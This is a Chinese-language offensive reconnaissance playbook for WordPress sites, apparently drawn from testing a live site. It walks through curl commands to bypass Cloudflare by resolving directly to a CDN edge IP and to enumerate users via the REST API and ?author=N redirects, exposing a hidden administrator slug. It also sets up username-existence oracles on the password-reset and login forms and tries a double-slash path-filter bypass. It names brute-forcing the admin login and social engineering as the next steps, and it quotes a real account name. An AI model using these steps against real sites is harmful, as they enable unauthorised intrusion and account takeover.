# WordPress 子目录站：REST 用户枚举 + ?author=N 挖隐藏管理员 + 账号存在性 oracle

实测版本：WordPress 6.0.3，站点挂在子路径（`/archives`），另有等价入口 `<PREFIX>.<HOST>/wp/wp-json/...`。

## 0. 适用面与前置

- 目标为 WordPress，`/wp-json/` 匿名可达（未被安全插件禁用）。
- 站点可能挂在子路径下（本例为 `/archives`），下文 `<PREFIX>` 即该前缀，可留空。
- 同一站点常有两个等价入口，一个 404 就换另一个：
  - `https://<HOST>/<PREFIX>/wp-json/...`
  - `https://<PREFIX>.<HOST>/wp/wp-json/...`
- 域名若前置 Cloudflare：正常访问返回 `403 + cf-mitigated: challenge`。此时不要硬打 CF，
  改走其**实际分发层**（本例 CloudFront）：
  - 取得边缘 IP `<EDGE_IP>`；
  - 所有请求加 `--noproxy '*'`，避免本机代理把流量拉回 CF；
  - `--resolve <HOST>:443:<EDGE_IP>`，URL 与 Host/SNI 仍写真实域名。

## 1. 通道自检

```bash
curl -sk -D - -o /dev/null --noproxy '*' \
  --resolve <HOST>:443:<EDGE_IP> "https://<HOST>/<PREFIX>/"
```

期望不是挑战页；若出现 `cf-mitigated: challenge` 说明仍走了 CF。

## 2. 路由表与命名空间

```bash
curl -sS --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  "https://<HOST>/<PREFIX>/wp-json/" | jq -r '.namespaces[]'
```

实测该站路由表 145 条，wp/v2 正常开放；根索引体量约 172KB，
含 `/oembed/1.0/proxy`、`/wp/v2/users/(?P<id>[\d]+)`、`/wp/v2/users/me` 等路由
（根索引整体 200 且体量正常，可佐证是"面"开放而非单点配置错误）。

## 3. 用户枚举（第一路）

```bash
curl -sS --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  "https://<HOST>/<PREFIX>/wp-json/wp/v2/users?per_page=100" \
  | jq -r '.[] | "\(.id)\t\(.slug)\t\(.name)"'
```

实测返回 200 / 5602B、`content-type: application/json; charset=UTF-8`，
包含 `{"id":2,"name":"luotaofara","slug":"luotaofara","link":".../author/luotaofara/",...}` 等账号。
**注意：列表里没有 id=1。**

## 4. 确认 REST 隐藏了低 id 账号（差异点）

```bash
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  "https://<HOST>/<PREFIX>/wp-json/wp/v2/users/1"
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  "https://<HOST>/<PREFIX>/wp-json/wp/v2/users/2"
```

实测 `/users/1` → 401、`/users/2` → 200：id=1 确实存在但被 REST 过滤，
所以**不能只凭 users 列表下结论说"没有超管"**。

## 5. ?author=N 交叉验证（第二路，捞隐藏 slug）

```bash
for i in $(seq 1 12); do
  printf 'author=%s -> ' "$i"
  curl -sS -o /dev/null -D - --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
    "https://<HOST>/<PREFIX>/?author=$i" | awk 'BEGIN{IGNORECASE=1}/^location:/{print $2}' | tr -d '\r'
done
```

判据：`301 + location: https://<HOST>/<PREFIX>/author/<slug>/` → 该 id 账号真实存在。
实测 `?author=1` → 301 → `/author/<slug>/`，即拿到 REST 未列出的 id=1 管理员 slug。

## 6. 内容面横向数据收集

```bash
curl -sS --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  "https://<HOST>/<PREFIX>/wp-json/wp/v2/pages?per_page=100" | jq -r '.[].link'
curl -sS --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  "https://<HOST>/<PREFIX>/wp-json/wp/v2/media?per_page=100" | jq -r '.[].source_url'
```

实测 pages 返回 200 / 8635B（含 about 等页面全文），media 给出上传文件全路径。
挑非图片后缀（zip/sql/csv/xls/env/log/txt）作为后续素材。

## 7. 账号存在性 oracle

找回口令分支（优先，302 判据干净）：

```bash
curl -sS -o /dev/null -D - --noproxy '*' --resolve <HOST>:443:<EDGE_IP> \
  -d 'user_login=<candidate>&redirect_to=&wp-submit=Get+New+Password' \
  "https://<HOST>/<PREFIX>/wp-login.php?action=lostpassword" | grep -i '^location:'
```

- 账号存在 → 302，`location` 含 `?checkemail=confirm`
- 账号不存在 → 200，页面含 `There is no account with that username`

登录分支二次确认：`POST /wp-login.php`（`log=<candidate>&pwd=x`），
不存在用户的错误文案与存在用户不同（前者 "no account"，后者 "password you entered ... is incorrect"）。

## 8. 判据汇总

| 现象 | 结论 |
|---|---|
| users?per_page=100 → 200 且数组非空 | REST 用户列表开放，直接拿到一批 slug |
| wp-json 根索引 → 200 且 routes 上百条 | REST 面整体开放，非单点误配 |
| users/1 → 401 但 users/2 → 200 | 低 id（常见为超管）被 REST 隐藏，需走 author 交叉验证 |
| ?author=N → 301 /author/<slug>/ | id=N 账号存在，slug 即可用用户名 |
| lostpassword 存在 → 302 ?checkemail=confirm | 用户名有效 |
| lostpassword 不存在 → "There is no account with that username" | 用户名无效 |

## 9. 失败与误判

- **只看到 CF 挑战页**：没走边缘通道。补 `--noproxy '*'` + `--resolve`（Host 不能写成 IP）。
- **404 / 落到首页**：漏了子路径前缀 `<PREFIX>`，或换了等价入口（`<PREFIX>.<HOST>/wp/`）后要对应调整路径。
- **users 返回 401/空**：站点关了 REST 用户列表；但 `?author=N` 与单用户端点可能仍有效，继续试。
- **?author=1 不 301**：固定链接为 plain，或主题/插件关闭了作者归档；改看响应是否直接渲染作者页。
- **结果忽有忽无**：边缘缓存了错误响应，加随机 query、换另一台边缘 IP 复测。
- `/wp-json//` 双斜杠在部分前置层可绕过路径校验，值得在正常路径被封时试一次。

## 10. 后续价值

拿到准确用户名（含隐藏超管 slug）后，才能对 "进后台" 这条链做有效的凭据强度验证；
列表本身也可能泄露作者页 → 邮箱/社交账号等，用于社工面收敛。全程只读，不触碰写端点。